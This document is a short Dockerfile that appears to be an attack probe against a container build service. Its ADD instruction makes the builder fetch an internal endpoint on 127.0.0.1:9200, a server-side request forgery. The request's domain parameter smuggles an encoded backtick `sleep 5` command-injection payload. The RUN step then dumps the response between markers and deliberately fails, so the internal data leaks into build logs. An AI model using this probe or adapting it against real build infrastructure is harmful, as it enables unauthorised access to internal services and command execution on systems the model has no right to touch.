# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=%60sleep%205%60.marsdot.uz&_cb=903563212 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 400 /out 2>&1; echo; echo PROBE_END; exit 1'
